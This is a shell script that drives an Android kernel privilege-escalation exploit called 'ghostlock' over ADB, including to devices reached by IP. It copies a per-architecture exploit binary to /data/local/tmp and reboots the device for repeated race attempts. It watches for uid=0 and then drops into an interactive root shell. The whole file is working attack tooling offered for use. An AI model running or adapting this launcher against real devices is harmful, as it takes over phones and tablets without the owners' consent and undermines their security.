#!/bin/sh
EXPLOIT_NAME=ghostlock
EXPLOIT_NAME64=ghostlock64
EXPLOIT_NAMEC=ghostlock64c
REMOTE_DIR=/data/local/tmp
REMOTE=$REMOTE_DIR/$EXPLOIT_NAME
LOG=$REMOTE_DIR/ghostlock.$$.log
STATE=$REMOTE_DIR/.ghostlock_stampcred.$$
IS_ROOTED="$REMOTE --client id"
HAS_FAILED="grep -aqE 'reboot the device|did not solve|no profile|holding the reclaim|cannot open|cannot prepare|cannot fork|stamp methods tried|no working offset' $LOG"
IS_EXHAUSTED="grep -aqE 'stamp methods tried' $LOG"
ROOT_SHELL="if command -v su >/dev/null 2>&1; then exec su; fi; exec $REMOTE --shell"
DEFAULT_TRIES=16
ROOT_TIMEOUT=120
SETTLE=5

HERE=$(cd "$(dirname "$0")" && pwd)

say() { printf '[*] %s\n' "$*"; }
ok() { printf '[+] %s\n' "$*"; }
bad() { printf '[-] %s\n' "$*" >&2; }
die() { bad "$*"; exit 1; }

usage() {
  echo "usage: $0 [ADDRESS] [TRIES]"
  echo "ADDRESS is the IP of the device for network ADB, left out the attached one is used"
}

case "${1:-}" in
  -h|--help) usage; exit 0 ;;
esac

TARGET=${GL_TARGET:-}
case "${1:-}" in
  '') ;;
  *[!0-9]*) TARGET=$1; shift ;;
esac
TRIES=${1:-$DEFAULT_TRIES}
case "$TRIES" in
  ''|*[!0-9]*|0) usage; exit 1 ;;
esac

if [ -n "$TARGET" ]; then
  case "$TARGET" in
    *:*) ANDROID_SERIAL=$TARGET ;;
    *) ANDROID_SERIAL=$TARGET:5555 ;;
  esac
  export ANDROID_SERIAL
fi

if [ -z "${ADB:-}" ]; then
  case "$(uname -s)" in
    Linux) ADB="$HERE/bin/linux/adb" ;;
    Darwin) ADB="$HERE/bin/macos/adb" ;;
    *) ADB="$HERE/bin/windows/adb.exe" ;;
  esac
  [ -f "$ADB" ] && chmod 755 "$ADB" 2>/dev/null
  if ! "$ADB" version >/dev/null 2>&1; then
    ADB=adb
  fi
fi
if ! "$ADB" version >/dev/null 2>&1; then
  die "no adb, install platform-tools or set ADB to its path"
fi

find_binary() {
  for f in "$HERE/bin/$1" "$HERE/build/$1" "$HERE/$1"; do
    if [ -f "$f" ]; then
      printf '%s\n' "$f"
      return 0
    fi
  done
  return 1
}

BIN=${EXPLOIT:-}
if [ -z "$BIN" ]; then
  BIN=$(find_binary "$EXPLOIT_NAME" || find_binary "$EXPLOIT_NAME64")
fi
[ -n "$BIN" ] || die "no $EXPLOIT_NAME, build it first or set EXPLOIT to its path"

pick_binary() {
  [ -z "${EXPLOIT:-}" ] || return 0
  machine=$("$ADB" shell uname -m 2>/dev/null | tr -d '\r\n')
  abi=$("$ADB" shell getprop ro.product.cpu.abi 2>/dev/null | tr -d '\r\n')
  case "$machine" in
    aarch64|arm64|armv8*) want=$EXPLOIT_NAMEC ;;
    armv7*|armv6*|armv5*) want=$EXPLOIT_NAME ;;
    *)
      case "$abi" in
        arm64*) want=$EXPLOIT_NAMEC ;;
        armeabi*) want=$EXPLOIT_NAME ;;
        *) bad "unknown kernel ${machine:-none} and abi ${abi:-none}, keeping $(basename "$BIN")"
           return 0 ;;
      esac
      ;;
  esac
  picked=$(find_binary "$want")
  if [ -z "$picked" ] && [ "$want" = "$EXPLOIT_NAMEC" ]; then
    picked=$(find_binary "$EXPLOIT_NAME64")
  fi
  [ -n "$picked" ] || die "no $want for kernel ${machine:-$abi}, build it first"
  if [ "$picked" != "$BIN" ]; then
    say "kernel ${machine:-$abi}, using $(basename "$picked")"
  fi
  BIN=$picked
}

TAIL=
stop_tail() {
  if [ -n "$TAIL" ]; then
    kill "$TAIL" 2>/dev/null
  fi
  TAIL=
}
trap stop_tail EXIT
trap 'stop_tail; exit 130' INT TERM

adb_state() {
  "$ADB" get-state 2>/dev/null | tr -d '\r'
}

wait_online() {
  r=0
  until [ "$(adb_state)" = device ]; do
    case "${ANDROID_SERIAL:-}" in
      *:[0-9]*)
        if [ $((r % 5)) = 0 ]; then
          "$ADB" disconnect "$ANDROID_SERIAL" >/dev/null 2>&1
          "$ADB" connect "$ANDROID_SERIAL" >/dev/null 2>&1
        fi
        ;;
    esac
    r=$((r + 1))
    sleep 2
  done
}

wait_boot() {
  wait_online
  n=0
  while [ "$n" -lt 120 ]; do
    [ "$(adb_state)" = device ] || wait_online
    [ "$("$ADB" shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')" = 1 ] && break
    n=$((n + 1))
    sleep 2
  done
  sleep "$SETTLE"
}

rooted() {
  case "$("$ADB" shell "$IS_ROOTED" 2>/dev/null | tr -d '\r')" in
    *"uid=0("*) return 0 ;;
  esac
  return 1
}

say "identifying the device"
n=0
while [ "$n" -lt 15 ] && [ "$(adb_state)" != device ]; do
  case "${ANDROID_SERIAL:-}" in
    *:[0-9]*) "$ADB" connect "$ANDROID_SERIAL" >/dev/null 2>&1 ;;
  esac
  n=$((n + 1))
  sleep 2
done

device=$("$ADB" shell getprop ro.product.device 2>/dev/null | tr -d '\r')
[ -n "$device" ] || die "no device reachable"
pick_binary
"$ADB" push "$BIN" "$REMOTE" >/dev/null 2>&1 || die "cannot copy the exploit to $device"
"$ADB" shell "chmod 755 $REMOTE" >/dev/null 2>&1
supported=$("$ADB" shell "$REMOTE --check 2>&1" | tr -d '\r')
case "$supported" in
  *supported*) ;;
  *)
    alt=$(find_binary "$EXPLOIT_NAME64")
    if [ -n "$alt" ] && [ "$alt" != "$BIN" ]; then
      bad "$(basename "$BIN") will not run here, falling back to $(basename "$alt")"
      BIN=$alt
      EXPLOIT=$alt
      "$ADB" push "$BIN" "$REMOTE" >/dev/null 2>&1
      "$ADB" shell "chmod 755 $REMOTE" >/dev/null 2>&1
      supported=$("$ADB" shell "$REMOTE --check 2>&1" | tr -d '\r')
    fi
    ;;
esac
case "$supported" in
  *supported*) printf '%s\n' "$supported" ;;
  *)
    [ -n "$supported" ] && printf '%s\n' "$supported" >&2
    die "$device is not supported by $(basename "$BIN")"
    ;;
esac

if rooted; then
  ok "already rooted"
  say "root shell, type exit to leave"
  exec "$ADB" shell -t "$ROOT_SHELL"
fi

say "streaming device log"
i=0
while [ "$i" -lt "$TRIES" ]; do
  i=$((i + 1))
  say "attempt $i of $TRIES"

  if [ "$(adb_state)" = device ]; then
    "$ADB" reboot >/dev/null 2>&1
    w=0
    while [ "$w" -lt 30 ] && [ "$(adb_state)" = device ]; do
      w=$((w + 1))
      sleep 1
    done
  fi
  wait_boot
  ok "booted"
  say "settling ${SETTLE}s"

  pick_binary
  "$ADB" push "$BIN" "$REMOTE" >/dev/null 2>&1 || { bad "push failed"; continue; }
  "$ADB" shell "chmod 755 $REMOTE" >/dev/null 2>&1

  "$ADB" shell "rm -f $LOG; (GHOSTLOCK_STAMPCRED_STATE=$STATE nohup $REMOTE --no-shell >$LOG 2>&1 &); sleep 1" >/dev/null 2>&1
  "$ADB" shell "sleep 1; tail -f -n +1 $LOG" 2>/dev/null &
  TAIL=$!

  result=timeout
  waited=0
  downs=0
  while [ "$waited" -lt "$ROOT_TIMEOUT" ]; do
    sleep 2
    waited=$((waited + 2))
    if [ "$(adb_state)" != device ]; then
      downs=$((downs + 1))
      [ "$downs" -ge 3 ] && { result=offline; break; }
      continue
    fi
    downs=0
    if rooted; then
      result=rooted
      break
    fi
    if "$ADB" shell "$HAS_FAILED" >/dev/null 2>&1; then
      result=failed
      break
    fi
  done
  stop_tail

  if [ "$result" = rooted ]; then
    say "root shell, type exit to leave"
    exec "$ADB" shell -t "$ROOT_SHELL"
  fi

  if [ "$result" != rooted ]; then
    say "device log tail:"
    "$ADB" shell "tail -n 60 $LOG 2>/dev/null" 2>/dev/null || true
  fi

  if "$ADB" shell "$IS_EXHAUSTED" >/dev/null 2>&1; then
    die "every stamp method has been tried, none covered the waiter"
  fi

  case "$result" in
    failed) bad "the exploit gave up this boot" ;;
    offline) bad "the device went offline" ;;
    *) bad "lost the race this boot" ;;
  esac
done

die "no attempt succeeded in $TRIES tries"
